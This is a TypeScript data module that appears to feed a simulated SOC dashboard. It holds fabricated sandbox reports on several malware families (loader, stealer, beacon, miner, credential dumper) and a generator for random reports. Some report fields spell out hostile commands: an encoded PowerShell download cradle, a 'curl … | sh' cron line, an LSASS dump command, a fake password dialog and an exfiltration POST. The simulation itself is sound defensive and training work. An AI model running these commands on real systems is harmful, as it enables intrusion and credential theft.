// Aegis SOC — sandbox detonation model.
// Reports are deterministic so the simulated environment stays reproducible.

import type { Endpoint, Severity, Verdict } from "./types";
import { addMinutes, SIM_EPOCH } from "./format";
import { int, pick, rngFor } from "./rng";

export type SandboxVerdict = "malicious" | "suspicious" | "benign" | "evasive";

export type BehaviorCategory =
  | "process"
  | "file"
  | "registry"
  | "network"
  | "memory"
  | "evasion";

export interface SandboxBehavior {
  id: string;
  offsetSeconds: number;
  category: BehaviorCategory;
  title: string;
  detail: string;
  severity: Severity;
}

export interface SandboxSignature {
  id: string;
  name: string;
  severity: Severity;
  detail: string;
  engine: string;
}

export interface SandboxReport {
  id: string;
  fileName: string;
  filePath: string;
  sha256: string;
  md5: string;
  sizeBytes: number;
  fileType: string;
  submittedAt: string;
  submittedBy: string;
  source: "Email gateway" | "Endpoint quarantine" | "Manual upload" | "Threat hunt";
  endpointId?: string;
  hostname?: string;
  verdict: SandboxVerdict;
  score: number;
  family: string;
  status: "complete" | "analyzing";
  analysisSeconds: number;
  mitre: string[];
  tags: string[];
  signatures: SandboxSignature[];
  behaviors: SandboxBehavior[];
  network: Array<{ host: string; port: number; protocol: string; verdict: Verdict }>;
  dropped: Array<{ path: string; hash: string; verdict: Verdict }>;
  registry: Array<{ key: string; value: string; action: string }>;
  iocs: Array<{ type: "sha256" | "md5" | "domain" | "ip" | "registry"; value: string; verdict: Verdict }>;
  observed: { title: string; lines: string[] };
}

interface ReportSeed extends Omit<SandboxReport, "id" | "hostname"> {
  id: string;
}

const REPORT_SEEDS: ReportSeed[] = [
  {
    id: "SBX-2041",
    fileName: "Invoice_NWL-88412.docm",
    filePath: "C:\\Users\\druiz\\Downloads\\Invoice_NWL-88412.docm",
    sha256: "7c9e13d4a8b5f2e16d0c3a9b7e4f1d8c2a6b5e9f3d0a7c4b1e8f2a6d9c3b5e7f",
    md5: "9e7c5a3f1d9b7c5e3a1f9d7b5c3e1a9f",
    sizeBytes: 253_952,
    fileType: "Word macro-enabled document",
    submittedAt: addMinutes(SIM_EPOCH, -18),
    submittedBy: "Email gateway",
    source: "Email gateway",
    endpointId: "EP-014",
    verdict: "malicious",
    score: 94,
    family: "NWLocker loader",
    status: "complete",
    analysisSeconds: 214,
    mitre: ["T1566.001", "T1204.002", "T1059.001", "T1055", "T1071.001"],
    tags: ["phishing", "macro", "loader", "nwlocker"],
    signatures: [
      { id: "SIG-8812", name: "Macro auto-exec on document open", severity: "critical", detail: "AutoOpen macro launches a hidden PowerShell child process within 1.8 seconds.", engine: "Behavioral" },
      { id: "SIG-8830", name: "Encoded PowerShell with download cradle", severity: "critical", detail: "Base64 command downloads a second stage from cdn-updatesync.com.", engine: "Script" },
      { id: "SIG-8844", name: "Process hollowing into explorer.exe", severity: "high", detail: "Remote thread created in a suspended explorer.exe section.", engine: "Memory" },
      { id: "SIG-8871", name: "NWLocker ransom note string", severity: "high", detail: "Embedded configuration contains NWLocker note and extension map.", engine: "Static" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 2, category: "process", title: "WINWORD.EXE spawned PowerShell", detail: "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA…", severity: "critical" },
      { id: "BHV-2", offsetSeconds: 6, category: "network", title: "Downloaded stage2.dll", detail: "HTTPS GET https://cdn-updatesync.com/stage2.dll · 418 KB · certificate issued 3 days ago", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 11, category: "file", title: "Dropped wupdate.dll", detail: "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", severity: "high" },
      { id: "BHV-4", offsetSeconds: 17, category: "process", title: "Rundll32 loaded the payload", detail: "rundll32.exe C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll,Start", severity: "critical" },
      { id: "BHV-5", offsetSeconds: 24, category: "memory", title: "Injected into explorer.exe", detail: "QueueUserAPC into PID 3112 with RWX allocation of 1.4 MB.", severity: "high" },
      { id: "BHV-6", offsetSeconds: 38, category: "registry", title: "Persistence installed", detail: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinUpdateSvc", severity: "high" },
      { id: "BHV-7", offsetSeconds: 59, category: "evasion", title: "Defender exclusions attempted", detail: "Add-MpPreference -ExclusionPath C:\\ProgramData — blocked by policy.", severity: "high" },
      { id: "BHV-8", offsetSeconds: 84, category: "network", title: "Beacon check-in", detail: "TLS 443 to 185.199.108.53 with 60-second jitter.", severity: "critical" },
    ],
    network: [
      { host: "cdn-updatesync.com", port: 443, protocol: "HTTPS", verdict: "malicious" },
      { host: "185.199.108.53", port: 443, protocol: "TLS", verdict: "malicious" },
      { host: "20.190.151.7", port: 443, protocol: "HTTPS", verdict: "benign" },
    ],
    dropped: [
      { path: "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", hash: "9b7f2a4c8e1d6f3a0b5c9e2d7f4a1c8e3b6d9f2a5c8e1b4d7f0a3c6e9b2d5f8a", verdict: "malicious" },
      { path: "C:\\Users\\druiz\\AppData\\Roaming\\~WRS1A2.tmp", hash: "5c8e1b4d7f0a3c6e9b2d5f8a1c4e7b0d3f6a9c2e5b8d1f4a7c0e3b6d9f2a5c8e", verdict: "suspicious" },
    ],
    registry: [
      { key: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", value: "WinUpdateSvc = C:\\ProgramData\\wupdate.dll", action: "set" },
      { key: "HKCU\\Software\\Microsoft\\Office\\16.0\\Word\\Security", value: "VBAWarnings = 1", action: "set" },
    ],
    iocs: [
      { type: "sha256", value: "7c9e13d4a8b5f2e16d0c3a9b7e4f1d8c2a6b5e9f3d0a7c4b1e8f2a6d9c3b5e7f", verdict: "malicious" },
      { type: "domain", value: "cdn-updatesync.com", verdict: "malicious" },
      { type: "ip", value: "185.199.108.53", verdict: "malicious" },
      { type: "registry", value: "HKCU\\...\\Run\\WinUpdateSvc", verdict: "malicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "WINWORD.EXE  →  powershell.exe  →  rundll32.exe",
        "explorer.exe  ·  injected thread detected",
        "Security Center notification suppressed",
      ],
    },
  },
  {
    id: "SBX-2038",
    fileName: "AdobeReaderUpdate.dmg",
    filePath: "/Users/mayachen/Downloads/AdobeReaderUpdate.dmg",
    sha256: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    md5: "f4c1a8e2d7b0c3f6a9e2b5d8f1a4c7e0",
    sizeBytes: 1_884_160,
    fileType: "Apple disk image",
    submittedAt: addMinutes(SIM_EPOCH, -41),
    submittedBy: "Email gateway",
    source: "Email gateway",
    endpointId: "EP-052",
    verdict: "malicious",
    score: 88,
    family: "Atomic Stealer variant",
    status: "complete",
    analysisSeconds: 176,
    mitre: ["T1566.001", "T1204.002", "T1555.003", "T1056.001", "T1041"],
    tags: ["macos", "infostealer", "dmg", "keychain"],
    signatures: [
      { id: "SIG-9021", name: "Ad-hoc signed disk image bundle", severity: "high", detail: "Bundle identifier impersonates Adobe with an ad-hoc signature and no notarization.", engine: "Static" },
      { id: "SIG-9034", name: "Keychain and browser credential access", severity: "critical", detail: "Reads login.keychain-db and Chrome Safe Storage via osascript prompts.", engine: "Behavioral" },
      { id: "SIG-9039", name: "Clipboard replacement routine", severity: "high", detail: "Polls NSPasteboard and swaps crypto wallet addresses.", engine: "Behavioral" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 3, category: "process", title: "Installer spawned osascript", detail: "osascript -e 'display dialog \"Adobe Reader needs your password\"'", severity: "high" },
      { id: "BHV-2", offsetSeconds: 9, category: "file", title: "Copied helper to Application Support", detail: "/Users/mayachen/Library/Application Support/Adobe/AdobeUpdateHelper", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 14, category: "process", title: "Launched persistent LaunchAgent", detail: "launchctl load ~/Library/LaunchAgents/com.adobe.helper.plist", severity: "high" },
      { id: "BHV-4", offsetSeconds: 22, category: "file", title: "Harvested browser profiles", detail: "Chrome, Brave, and Firefox cookie and login databases staged in /tmp/.adobe", severity: "critical" },
      { id: "BHV-5", offsetSeconds: 35, category: "evasion", title: "TCC prompt suppression", detail: "Used osascript to request Full Disk Access under the Adobe display name.", severity: "high" },
      { id: "BHV-6", offsetSeconds: 48, category: "network", title: "Exfiltrated archive", detail: "POST https://adobe-analytics[.]click/upload · 2.1 MB", severity: "critical" },
    ],
    network: [
      { host: "adobe-analytics.click", port: 443, protocol: "HTTPS", verdict: "malicious" },
      { host: "93.184.216.34", port: 443, protocol: "TLS", verdict: "malicious" },
    ],
    dropped: [
      { path: "/Users/mayachen/Library/Application Support/Adobe/AdobeUpdateHelper", hash: "0c1e3a5b7d9f2a4c6e8b0d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c", verdict: "malicious" },
      { path: "/tmp/.adobe/browsers.zip", hash: "aa8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c", verdict: "malicious" },
    ],
    registry: [],
    iocs: [
      { type: "sha256", value: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", verdict: "malicious" },
      { type: "domain", value: "adobe-analytics.click", verdict: "malicious" },
      { type: "ip", value: "93.184.216.34", verdict: "malicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "macOS password prompt: “Adobe Reader needs your password”",
        "~/Library/LaunchAgents/com.adobe.helper.plist created",
        "Chrome profile archive staged in /tmp/.adobe",
      ],
    },
  },
  {
    id: "SBX-2036",
    fileName: "wupdate.dll",
    filePath: "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll",
    sha256: "9b7f2a4c8e1d6f3a0b5c9e2d7f4a1c8e3b6d9f2a5c8e1b4d7f0a3c6e9b2d5f8a",
    md5: "2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b",
    sizeBytes: 412_672,
    fileType: "Windows PE DLL (x64)",
    submittedAt: addMinutes(SIM_EPOCH, -64),
    submittedBy: "Quarantine",
    source: "Endpoint quarantine",
    endpointId: "EP-014",
    verdict: "malicious",
    score: 91,
    family: "Cobalt Strike beacon",
    status: "complete",
    analysisSeconds: 203,
    mitre: ["T1218.011", "T1055", "T1071.001", "T1573.002", "T1497.003"],
    tags: ["beacon", "cobalt-strike", "dll-sideload", "c2"],
    signatures: [
      { id: "SIG-9102", name: "Rundll32 export execution", severity: "high", detail: "Exports Start and DllRegisterServer for proxy execution.", engine: "Static" },
      { id: "SIG-9117", name: "Sleep-mask beacon behavior", severity: "critical", detail: "Sleeps 60s with 20% jitter and encrypts heap between callbacks.", engine: "Memory" },
      { id: "SIG-9126", name: "Default Cobalt Strike profile", severity: "critical", detail: "Malleable C2 indicators match the default jquery-c2.4.0 profile.", engine: "Network" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 4, category: "process", title: "Loaded by rundll32.exe", detail: "rundll32.exe wupdate.dll,Start", severity: "high" },
      { id: "BHV-2", offsetSeconds: 8, category: "memory", title: "Allocated RWX region", detail: "VirtualAlloc 0x100000 · PAGE_EXECUTE_READWRITE", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 19, category: "evasion", title: "Debugger and sandbox checks", detail: "Checked uptime, mouse movement, and loaded sbiedll.dll.", severity: "medium" },
      { id: "BHV-4", offsetSeconds: 61, category: "network", title: "Beacon callback", detail: "TLS 443 to 45.77.65.211 · 60s sleep · 20% jitter", severity: "critical" },
      { id: "BHV-5", offsetSeconds: 124, category: "process", title: "Spawned sacrificial process", detail: "notepad.exe suspended for post-exploitation job routing.", severity: "high" },
    ],
    network: [
      { host: "45.77.65.211", port: 443, protocol: "TLS", verdict: "malicious" },
      { host: "update.microsoft.com", port: 443, protocol: "HTTPS", verdict: "benign" },
    ],
    dropped: [
      { path: "C:\\Windows\\Temp\\beacon.log", hash: "4a8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c", verdict: "malicious" },
    ],
    registry: [],
    iocs: [
      { type: "sha256", value: "9b7f2a4c8e1d6f3a0b5c9e2d7f4a1c8e3b6d9f2a5c8e1b4d7f0a3c6e9b2d5f8a", verdict: "malicious" },
      { type: "ip", value: "45.77.65.211", verdict: "malicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "rundll32.exe loaded wupdate.dll",
        "Notepad spawned in a suspended state",
        "Outbound TLS beacon every 60 seconds",
      ],
    },
  },
  {
    id: "SBX-2032",
    fileName: "DriverBoost.exe",
    filePath: "C:\\ProgramData\\DriverBoost\\DriverBoost.exe",
    sha256: "f1e2d3c4b5a69788796a5b4c3d2e1f00112233445566778899aabbccddeeff01",
    md5: "7e6d5c4b3a291807f6e5d4c3b2a19080",
    sizeBytes: 3_442_688,
    fileType: "Windows PE executable (x64)",
    submittedAt: addMinutes(SIM_EPOCH, -93),
    submittedBy: "Maya Chen",
    source: "Manual upload",
    endpointId: "EP-021",
    verdict: "evasive",
    score: 73,
    family: "Signed driver abuse",
    status: "complete",
    analysisSeconds: 268,
    mitre: ["T1068", "T1543.003", "T1553.002", "T1497.001"],
    tags: ["byovd", "signed-driver", "evasive", "driver"],
    signatures: [
      { id: "SIG-9204", name: "Vulnerable signed driver drop", severity: "critical", detail: "Drops a signed 2019 driver with a known arbitrary-write primitive.", engine: "Static" },
      { id: "SIG-9211", name: "Code integrity bypass", severity: "high", detail: "Uses the driver to patch ci.dll and load an unsigned kernel module.", engine: "Kernel" },
      { id: "SIG-9219", name: "Analysis delay exceeds threshold", severity: "medium", detail: "Executes only after 4 minutes of idle time in the guest.", engine: "Sandbox" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 8, category: "file", title: "Dropped driver payload", detail: "C:\\Windows\\System32\\drivers\\dbutil64.sys", severity: "critical" },
      { id: "BHV-2", offsetSeconds: 22, category: "process", title: "Created kernel service", detail: "sc create dbutil binPath= C:\\Windows\\System32\\drivers\\dbutil64.sys", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 54, category: "evasion", title: "Idle wait before payload", detail: "No malicious action until 240 seconds of no user input.", severity: "medium" },
      { id: "BHV-4", offsetSeconds: 241, category: "memory", title: "Kernel callback registered", detail: "PsSetCreateProcessNotifyRoutine used to hide a user-mode process.", severity: "critical" },
    ],
    network: [
      { host: "drivers.driverboost-cdn.net", port: 443, protocol: "HTTPS", verdict: "suspicious" },
    ],
    dropped: [
      { path: "C:\\Windows\\System32\\drivers\\dbutil64.sys", hash: "0a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f9", verdict: "malicious" },
    ],
    registry: [
      { key: "HKLM\\SYSTEM\\CurrentControlSet\\Services\\dbutil", value: "ImagePath = system32\\drivers\\dbutil64.sys", action: "set" },
      { key: "HKLM\\SYSTEM\\CurrentControlSet\\Services\\dbutil", value: "Start = 0", action: "set" },
    ],
    iocs: [
      { type: "sha256", value: "f1e2d3c4b5a69788796a5b4c3d2e1f00112233445566778899aabbccddeeff01", verdict: "suspicious" },
      { type: "domain", value: "drivers.driverboost-cdn.net", verdict: "suspicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "Driver installation prompt shown and auto-approved",
        "dbutil64.sys service started",
        "No visible window after 4 minutes",
      ],
    },
  },
  {
    id: "SBX-2019",
    fileName: "RMMAgent.exe",
    filePath: "C:\\Users\\Public\\Documents\\RMMAgent.exe",
    sha256: "89abcdef0123456789abcdef0123456789abcdef0123456789abcdef01234567",
    md5: "0123456789abcdef0123456789abcdef",
    sizeBytes: 8_912_896,
    fileType: "Windows PE executable (x64)",
    submittedAt: addMinutes(SIM_EPOCH, -132),
    submittedBy: "Tier 1 triage",
    source: "Endpoint quarantine",
    endpointId: "EP-031",
    verdict: "suspicious",
    score: 66,
    family: "RMM tool abuse",
    status: "complete",
    analysisSeconds: 121,
    mitre: ["T1219", "T1543.003", "T1059.001", "T1105"],
    tags: ["rmm", "remote-access", "dual-use", "unsigned"],
    signatures: [
      { id: "SIG-9301", name: "Remote monitoring tool in user-writable path", severity: "high", detail: "Executable runs from C:\\Users\\Public instead of Program Files.", engine: "Static" },
      { id: "SIG-9308", name: "Unattended access service", severity: "medium", detail: "Installs a service with a fixed password for unattended sessions.", engine: "Behavioral" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 5, category: "process", title: "Installed RMM service", detail: "RMMAgent.exe /install /silent /password Aegis2026!", severity: "high" },
      { id: "BHV-2", offsetSeconds: 17, category: "network", title: "Connected to relay", detail: "TLS 443 to relay.remote-support[.]io", severity: "medium" },
      { id: "BHV-3", offsetSeconds: 33, category: "process", title: "Spawned interactive shell", detail: "cmd.exe /c whoami && ipconfig — initiated by remote session.", severity: "high" },
    ],
    network: [
      { host: "relay.remote-support.io", port: 443, protocol: "TLS", verdict: "suspicious" },
    ],
    dropped: [],
    registry: [
      { key: "HKLM\\SYSTEM\\CurrentControlSet\\Services\\RMMAgent", value: "ImagePath = C:\\Users\\Public\\Documents\\RMMAgent.exe", action: "set" },
    ],
    iocs: [
      { type: "sha256", value: "89abcdef0123456789abcdef0123456789abcdef0123456789abcdef01234567", verdict: "suspicious" },
      { type: "domain", value: "relay.remote-support.io", verdict: "suspicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "RMM console opened with unattended access enabled",
        "Remote operator spawned cmd.exe",
        "Service registered for automatic start",
      ],
    },
  },
  {
    id: "SBX-2012",
    fileName: "pkg.zip",
    filePath: "/var/www/html/uploads/pkg.zip",
    sha256: "5a8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c",
    md5: "a1b2c3d4e5f60718293a4b5c6d7e8f90",
    sizeBytes: 2_244_608,
    fileType: "ZIP archive",
    submittedAt: addMinutes(SIM_EPOCH, -186),
    submittedBy: "Threat hunt",
    source: "Threat hunt",
    endpointId: "EP-073",
    verdict: "malicious",
    score: 86,
    family: "Linux crypto-miner + web shell",
    status: "complete",
    analysisSeconds: 192,
    mitre: ["T1105", "T1059.004", "T1053.003", "T1496", "T1222"],
    tags: ["linux", "cryptominer", "web-shell", "persistence"],
    signatures: [
      { id: "SIG-9402", name: "XMRig stratum configuration", severity: "critical", detail: "Embedded config points to pool.minexmr.com:4444 with wallet prefix 4A.", engine: "Static" },
      { id: "SIG-9408", name: "PHP web shell with command execution", severity: "critical", detail: "ws.php accepts base64 commands via POST parameter c.", engine: "Static" },
      { id: "SIG-9414", name: "Cron persistence", severity: "high", detail: "Writes /etc/cron.d/update-check every five minutes.", engine: "Behavioral" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 3, category: "file", title: "Extracted archive", detail: "/tmp/.x/{install.sh, ws.php, xmrig}", severity: "high" },
      { id: "BHV-2", offsetSeconds: 8, category: "process", title: "install.sh executed", detail: "bash /tmp/.x/install.sh --quiet", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 19, category: "registry", title: "Created cron job", detail: "/etc/cron.d/update-check → curl pool.minexmr.com | sh", severity: "high" },
      { id: "BHV-4", offsetSeconds: 31, category: "process", title: "Started miner", detail: "xmrig --donate-level 1 --background --max-cpu-usage 85", severity: "critical" },
      { id: "BHV-5", offsetSeconds: 44, category: "network", title: "Mining pool connection", detail: "stratum+tcp://pool.minexmr.com:4444", severity: "critical" },
    ],
    network: [
      { host: "pool.minexmr.com", port: 4444, protocol: "Stratum", verdict: "malicious" },
      { host: "45.9.148.37", port: 3333, protocol: "Stratum", verdict: "malicious" },
    ],
    dropped: [
      { path: "/tmp/.x/xmrig", hash: "5a8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c", verdict: "malicious" },
      { path: "/var/www/html/uploads/ws.php", hash: "7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c1e4b7d0f", verdict: "malicious" },
    ],
    registry: [],
    iocs: [
      { type: "sha256", value: "5a8c1e4b7d0f3a6c9e2b5d8f1a4c7e0b3d6f9a2c5e8b1d4f7a0c3e6b9d2f5a8c", verdict: "malicious" },
      { type: "domain", value: "pool.minexmr.com", verdict: "malicious" },
      { type: "ip", value: "45.9.148.37", verdict: "malicious" },
    ],
    observed: {
      title: "Host after detonation",
      lines: [
        "CPU pinned at 85% by xmrig",
        "cron.d persisted the installer",
        "Web shell listening on /uploads/ws.php",
      ],
    },
  },
  {
    id: "SBX-2004",
    fileName: "procdump64.exe",
    filePath: "C:\\Windows\\Temp\\procdump64.exe",
    sha256: "3f7a1c9e5b2d8f0a6c4e1b7d9f3a5c8e2b6d0f4a7c1e9b5d3f8a2c6e0b4d7f1a",
    md5: "b1c3e5a7d9f2b4c6e8a0d3f5b7c9e1a4",
    sizeBytes: 1_048_576,
    fileType: "Windows PE executable (x64)",
    submittedAt: addMinutes(SIM_EPOCH, -241),
    submittedBy: "Daniel Ruiz",
    source: "Manual upload",
    endpointId: "EP-014",
    verdict: "suspicious",
    score: 58,
    family: "Dual-use credential dumping tool",
    status: "complete",
    analysisSeconds: 96,
    mitre: ["T1003.001", "T1036.005", "T1059.003"],
    tags: ["dual-use", "credential-dumping", "signed", "lsass"],
    signatures: [
      { id: "SIG-9501", name: "LSASS memory access", severity: "critical", detail: "Opens lsass.exe with PROCESS_ALL_ACCESS and writes a full dump.", engine: "Behavioral" },
      { id: "SIG-9506", name: "Microsoft-signed administration tool", severity: "info", detail: "Binary is validly signed by Microsoft Sysinternals.", engine: "Static" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 2, category: "process", title: "Accepted EULA and targeted LSASS", detail: "procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp", severity: "critical" },
      { id: "BHV-2", offsetSeconds: 9, category: "file", title: "Wrote credential dump", detail: "C:\\Windows\\Temp\\lsass.dmp · 48 MB", severity: "critical" },
      { id: "BHV-3", offsetSeconds: 16, category: "evasion", title: "Renamed admin tool", detail: "Original file name procdump.exe was renamed to svcupdate.exe before execution.", severity: "medium" },
    ],
    network: [],
    dropped: [
      { path: "C:\\Windows\\Temp\\lsass.dmp", hash: "c1e3a5b7d9f2a4c6e8b0d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c", verdict: "malicious" },
    ],
    registry: [],
    iocs: [
      { type: "sha256", value: "3f7a1c9e5b2d8f0a6c4e1b7d9f3a5c8e2b6d0f4a7c1e9b5d3f8a2c6e0b4d7f1a", verdict: "suspicious" },
    ],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "LSASS dump completed in 7 seconds",
        "lsass.dmp written to C:\\Windows\\Temp",
        "No outbound traffic observed",
      ],
    },
  },
  {
    id: "SBX-1997",
    fileName: "AegisAgentInstaller.exe",
    filePath: "C:\\IT\\Packages\\AegisAgentInstaller.exe",
    sha256: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
    md5: "c3d5e7a9b1f2d4c6e8a0b3d5f7c9e1a4",
    sizeBytes: 14_680_064,
    fileType: "Windows PE executable (x64)",
    submittedAt: addMinutes(SIM_EPOCH, -302),
    submittedBy: "Priya Nair",
    source: "Manual upload",
    endpointId: "EP-073",
    verdict: "benign",
    score: 6,
    family: "Known enterprise installer",
    status: "complete",
    analysisSeconds: 74,
    mitre: [],
    tags: ["false-positive", "signed", "installer"],
    signatures: [
      { id: "SIG-9601", name: "Valid Aegis Security signature", severity: "info", detail: "Authenticode chain terminates at DigiCert Trusted Root G4.", engine: "Static" },
      { id: "SIG-9604", name: "No malicious behavior observed", severity: "info", detail: "Installer writes only to Program Files and the Aegis service registry key.", engine: "Behavioral" },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 2, category: "file", title: "Extracted signed payloads", detail: "C:\\Program Files\\Aegis\\{agent.exe, sensor.sys}", severity: "info" },
      { id: "BHV-2", offsetSeconds: 11, category: "process", title: "Registered sensor service", detail: "sc create AegisSensor binPath= C:\\Program Files\\Aegis\\agent.exe", severity: "info" },
      { id: "BHV-3", offsetSeconds: 21, category: "network", title: "Contacted enrollment endpoint", detail: "HTTPS 443 to enroll.aegis-soc.example", severity: "info" },
    ],
    network: [
      { host: "enroll.aegis-soc.example", port: 443, protocol: "HTTPS", verdict: "benign" },
    ],
    dropped: [
      { path: "C:\\Program Files\\Aegis\\agent.exe", hash: "b2c4e6a8d0f2b4d6c8e0a2b4d6f8c0e2a4b6d8f0c2e4a6b8d0f2c4e6a8b0d2f4", verdict: "benign" },
    ],
    registry: [
      { key: "HKLM\\SYSTEM\\CurrentControlSet\\Services\\AegisSensor", value: "ImagePath = C:\\Program Files\\Aegis\\agent.exe", action: "set" },
    ],
    iocs: [],
    observed: {
      title: "Desktop after detonation",
      lines: [
        "Aegis sensor installer completed",
        "Service started and enrolled successfully",
        "No persistence or exfiltration observed",
      ],
    },
  },
];

export function buildSandboxReports(endpoints: Endpoint[]): SandboxReport[] {
  const byId = new Map(endpoints.map((endpoint) => [endpoint.id, endpoint]));
  return REPORT_SEEDS.map((seed) => ({
    ...seed,
    hostname: seed.endpointId ? byId.get(seed.endpointId)?.hostname : undefined,
  })).sort((a, b) => b.submittedAt.localeCompare(a.submittedAt));
}

export function buildAdHocReport(
  hash: string,
  fileName: string,
  endpoints: Endpoint[],
  submittedAt: string,
  submittedBy: string,
): SandboxReport {
  const normalized = hash.trim().toLowerCase();
  const rng = rngFor(normalized || fileName);
  const roll = rng();
  const verdict: SandboxVerdict = roll > 0.62 ? "malicious" : roll > 0.3 ? "suspicious" : "benign";
  const score = verdict === "malicious" ? int(rng, 78, 97) : verdict === "suspicious" ? int(rng, 44, 72) : int(rng, 2, 18);
  const endpoint = endpoints[int(rng, 0, Math.max(0, endpoints.length - 1))];
  const families = ["Cobalt Strike beacon", "NWLocker loader", "Lumma Stealer", "Signed driver abuse", "Unknown packer"];
  const mitrePool = ["T1204.002", "T1059.001", "T1055", "T1071.001", "T1547.001", "T1105", "T1497.003", "T1003.001"];
  const sha = normalized.length >= 32 ? normalized : `${normalized}${"0".repeat(Math.max(0, 64 - normalized.length))}`.slice(0, 64);
  const isMalicious = verdict === "malicious";
  const family = isMalicious ? pick(rng, families) : verdict === "suspicious" ? "Potentially unwanted application" : "No family match";
  const c2 = `${pick(rng, ["cdn", "relay", "sync"])}-${int(rng, 10, 99)}.${pick(rng, ["updatesync", "metricflow", "telemetryhub"])}.com`;
  return {
    id: `SBX-${int(rng, 2100, 2999)}`,
    fileName: fileName.trim() || "submitted-sample.bin",
    filePath: `C:\\Users\\Public\\${fileName.trim() || "submitted-sample.bin"}`,
    sha256: sha,
    md5: sha.slice(0, 32),
    sizeBytes: int(rng, 48_000, 9_400_000),
    fileType: fileName.endsWith(".dll") ? "Windows PE DLL (x64)" : fileName.endsWith(".dmg") ? "Apple disk image" : fileName.endsWith(".zip") ? "ZIP archive" : "Windows PE executable (x64)",
    submittedAt,
    submittedBy,
    source: "Manual upload",
    endpointId: endpoint?.id,
    hostname: endpoint?.hostname,
    verdict,
    score,
    family,
    status: "analyzing",
    analysisSeconds: int(rng, 90, 240),
    mitre: isMalicious ? mitrePool.filter(() => rng() > 0.45) : [],
    tags: isMalicious ? ["manual-upload", "behavioral", "triage"] : verdict === "suspicious" ? ["manual-upload", "dual-use"] : ["false-positive", "clean"],
    signatures: [
      {
        id: `SIG-${int(rng, 9700, 9999)}`,
        name: isMalicious ? "Behavioral chain matches loader pattern" : verdict === "suspicious" ? "Dual-use tooling indicators" : "No malicious signature matched",
        severity: isMalicious ? "critical" : verdict === "suspicious" ? "medium" : "info",
        detail: isMalicious ? "Child process spawned from an Office or script host with an encoded command line." : verdict === "suspicious" ? "Administrative capability observed without clear malicious context." : "Static and behavioral engines returned no detections.",
        engine: "Behavioral",
      },
      {
        id: `SIG-${int(rng, 9700, 9999)}`,
        name: isMalicious ? "Outbound beacon after execution" : "Authenticode signature checked",
        severity: isMalicious ? "high" : "info",
        detail: isMalicious ? "Periodic TLS callback with jitter to an unrated destination." : "Signature chain and revocation status validated.",
        engine: isMalicious ? "Network" : "Static",
      },
    ],
    behaviors: [
      { id: "BHV-1", offsetSeconds: 3, category: "process", title: "Process started in the guest", detail: fileName.trim() || "submitted-sample.bin", severity: isMalicious ? "high" : "info" },
      { id: "BHV-2", offsetSeconds: 12, category: "file", title: "Wrote temporary artifacts", detail: "C:\\Users\\Public\\AppData\\Local\\Temp\\sample.tmp", severity: isMalicious ? "high" : "info" },
      { id: "BHV-3", offsetSeconds: 28, category: "network", title: isMalicious ? "Connected to command infrastructure" : "Checked vendor update endpoint", detail: isMalicious ? "TLS 443 to an unrated host with no SNI." : "HTTPS 443 to a signed vendor domain.", severity: isMalicious ? "critical" : "info" },
    ],
    network: isMalicious
      ? [{ host: c2, port: 443, protocol: "TLS", verdict: "malicious" }]
      : [],
    dropped: [],
    registry: [],
    iocs: isMalicious
      ? [
          { type: "sha256", value: sha, verdict: "malicious" },
          { type: "domain", value: c2, verdict: "malicious" },
        ]
      : [],
    observed: {
      title: "Desktop after detonation",
      lines: isMalicious
        ? ["Sample executed without a visible window", "Outbound TLS callback observed", "Behavioral score exceeded threshold"]
        : ["Sample completed without malicious behavior", "No persistence installed", "No outbound connections"],
    },
  };
}

export function verdictTone(verdict: SandboxVerdict): "danger" | "warn" | "ok" | "info" {
  if (verdict === "malicious") return "danger";
  if (verdict === "suspicious" || verdict === "evasive") return "warn";
  return "ok";
}
